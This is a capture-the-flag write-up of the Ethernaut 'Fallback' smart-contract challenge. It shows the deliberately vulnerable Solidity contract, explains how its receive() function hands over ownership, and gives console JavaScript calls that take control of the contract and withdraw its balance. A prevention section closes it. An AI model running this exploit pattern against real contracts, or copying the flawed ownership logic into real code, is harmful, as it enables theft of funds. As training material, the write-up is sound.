# [Challenge 1: Fallback](https://ethernaut.openzeppelin.com/level/0x3c34A342b2aF5e885FcaA3800dB5B205fEfa3ffB)

The goal of the challenge is to withdraw all funds from the contract.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Fallback {
    mapping(address => uint256) public contributions;
    address public owner;

    constructor() {
        owner = msg.sender;
        contributions[msg.sender] = 1000 * (1 ether);
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "caller is not the owner");
        _;
    }

    function contribute() public payable {
        require(msg.value < 0.001 ether);
        contributions[msg.sender] += msg.value;
        if (contributions[msg.sender] > contributions[owner]) {
            owner = msg.sender;
        }
    }

    function getContribution() public view returns (uint256) {
        return contributions[msg.sender];
    }

    function withdraw() public onlyOwner {
        payable(owner).transfer(address(this).balance);
    }

    receive() external payable {
        require(msg.value > 0 && contributions[msg.sender] > 0);
        owner = msg.sender;
    }
}
```
## 1. Understanding.
This contract assumes that everyone can `contribute`, but only owner can `withdraw`. There are two ways to become the owner:
1. One should send at least 1,000 ETH via `contribute`, which restricts the max amount of ETH to `0.001`. That makes it very expensive and long.
2. One can send ETH directly to the contract (since `receive()` is present), but should already have contributed something and send more than 0 ETH.

## 2. Hypothesize.
Looking at the two ways of becoming the owner, I came to the conclusion that the second way seems as a real vulnerability to the `onlyOwner` assumption. Indeed, the logic inside `receive()` undermines all previously stated security measures, allowing basically anyone who payed up to `0.001` ETH to become the owner.

**So, I pre-identified the necessary steps:**
1. Send something like `0.0001` ETH via `contribute()`;
2. Send any amount of ETH (let's also say `0.0001`), but this time directly to the contract, exploiting `receive()`;
3. After becoming the owner, `withdraw()` all funds.

## 3. Attack.
Here I used developer console, since all the actions above could be performed without the need to write a contract. The attack went like this:

**Step 1: send ETH via `contribute()`**
```javascript
await contract.contribute({
    value: toWei("0.0001", "ether")
});
```

Additionally, I checked the recorded `contributions` amount:
```javascript
await contract.getContribution();
```
It gave me `100000000000000` which is `0.0001` ETH - the transaction passed.

**Step 2: send ETH directly to the contract**
```javascript
await sendTransaction({
    from: player,
    to: instance,
    value: toWei("0.0001", "ether")
});
```

Check if I became the owner:
```javascript
await contract.owner();
```

The output was my address - now I have control over the contract.

**Step 3: withdraw all funds**
```javascript
await contract.withdraw();
```

Let's check the contract's balance:
```javascript
await getBalance(instance);
```

Return: `"0"` - all funds are gone

### **Challenge solved.**

## 4. Prevent.
This contract was deliberaltely rigged to be exploited in an obvious way, but still the best security measure here would be to get rid of the logic inside `receive()` or, even better, replace it with calling `contribute()`, preventing from both intentional and unintentional direct sending of ETH and keep the accounting consistent no matter which way funds were received.

And it's also better to entirely replace the ownership changing behaviour (if it's not intentional) and keep it separate from contribution accounting at all.